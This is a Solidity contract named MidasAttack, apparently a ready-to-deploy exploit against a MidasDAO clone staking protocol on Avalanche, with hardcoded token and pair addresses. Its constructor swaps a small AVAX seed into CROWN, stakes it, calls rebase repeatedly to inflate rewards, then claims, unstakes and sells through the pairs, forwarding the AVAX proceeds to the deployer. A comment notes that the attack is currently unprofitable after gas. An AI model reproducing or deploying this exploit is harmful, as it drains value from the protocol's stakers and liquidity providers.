// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

interface IERC20M {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWAVAXM is IERC20M {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IUniPairM is IERC20M {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}
interface IE2M is IERC20M { function circulatingSupply() external view returns (uint256); }
interface IE3M {
    function stake(uint256, address) external returns (bool);
    function claim(address) external;
    function unstake(uint256, bool) external;
    function rebase() external;
    function epoch() external view returns (uint256,uint256,uint32,uint32);
}

/// Single-transaction reproduction of the MidasDAO clone-staking reward-mint sequence at current state.
/// Deploy with msg.value = tiny AVAX seed (default 0.0001 AVAX); proceeds are unwrapped and sent to msg.sender.
/// NOTE: At 2026-12-31 state the economics are negative after gas (exit liquidity < gas); guard rails exist in script.
contract MidasAttack {
    IERC20M constant CROWN = IERC20M(0x39912D83acb4A373321387300f4FBE88Aa5d6F14);
    IE2M constant E2 = IE2M(0xeef736feFC77B9a49C6e6200FCf74BFc074a5080);
    IE3M constant E3 = IE3M(0xE752ED6e6e7aab8DF272804c6EdC242056dFB5E1);
    IWAVAXM constant WAVAX = IWAVAXM(0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7);
    IERC20M constant MIM = IERC20M(0x130966628846BFd36ff31a822705796e8cb8C18D);
    IUniPairM constant PAIR_CM = IUniPairM(0x089a9BF16453b519Fab02e40d143C0dcF9083778);
    IUniPairM constant PAIR_WM = IUniPairM(0x781655d802670bbA3c89aeBaaEa59D3182fD755D);

    constructor(uint256 nRebase) payable {
        require(msg.value > 0, "seed required");
        WAVAX.deposit{value: msg.value}();
        // WAVAX -> MIM via PAIR_WM (token0 MIM, token1 WAVAX)
        uint256 wavaxIn = WAVAX.balanceOf(address(this));
        WAVAX.transfer(address(PAIR_WM), wavaxIn);
        (uint112 m0, uint112 w0,) = PAIR_WM.getReserves();
        uint256 aw = wavaxIn * 997;
        uint256 mimOut = (uint256(m0) * aw) / (uint256(w0) * 1000 + aw);
        PAIR_WM.swap(mimOut, 0, address(this), hex"");
        // MIM -> CROWN via PAIR_CM (token0 MIM, token1 CROWN)
        uint256 mimBal = MIM.balanceOf(address(this));
        uint256 crownOut;
        {
            (uint112 cm0, uint112 c1,) = PAIR_CM.getReserves();
            uint256 aw2 = mimBal * 997;
            crownOut = (uint256(c1) * aw2) / (uint256(cm0) * 1000 + aw2);
        }
        MIM.transfer(address(PAIR_CM), mimBal);
        PAIR_CM.swap(0, crownOut, address(this), hex"");
        // stake, rebase nRebase times, claim, unstake
        uint256 stakeAmt = CROWN.balanceOf(address(this));
        require(stakeAmt > 0, "no crown");
        CROWN.approve(address(E3), type(uint256).max);
        E3.stake(stakeAmt, address(this));
        for (uint256 i = 0; i < nRebase; i++) { E3.rebase(); }
        E3.claim(address(this));
        uint256 scr = E2.balanceOf(address(this));
        E2.approve(address(E3), type(uint256).max);
        E3.unstake(scr, false);
        // sell CROWN -> MIM -> WAVAX -> AVAX -> owner
        uint256 crownNow = CROWN.balanceOf(address(this));
        if (crownNow > 0) {
            CROWN.transfer(address(PAIR_CM), crownNow);
            (uint112 cm0, uint112 c1,) = PAIR_CM.getReserves();
            uint256 bal = CROWN.balanceOf(address(PAIR_CM));
            uint256 amtIn = bal > uint256(c1) ? bal - uint256(c1) : 0;
            uint256 aw3 = amtIn * 997;
            uint256 mimOut2 = (uint256(cm0) * aw3) / (uint256(c1) * 1000 + aw3);
            if (mimOut2 > 0) PAIR_CM.swap(mimOut2, 0, address(this), hex"");
        }
        uint256 mimNow = MIM.balanceOf(address(this));
        if (mimNow > 0) {
            MIM.transfer(address(PAIR_WM), mimNow);
            (uint112 m0, uint112 w0,) = PAIR_WM.getReserves();
            uint256 balM = MIM.balanceOf(address(PAIR_WM));
            uint256 amtInM = balM > uint256(m0) ? balM - uint256(m0) : 0;
            uint256 aw4 = amtInM * 997;
            uint256 wavaxOut = (uint256(w0) * aw4) / (uint256(m0) * 1000 + aw4);
            if (wavaxOut > 0) PAIR_WM.swap(0, wavaxOut, address(this), hex"");
        }
        uint256 wavaxNow = WAVAX.balanceOf(address(this));
        if (wavaxNow > 0) {
            WAVAX.withdraw(wavaxNow);
            (bool ok,) = msg.sender.call{value: address(this).balance}("");
            require(ok, "avax send failed");
        }
    }
}
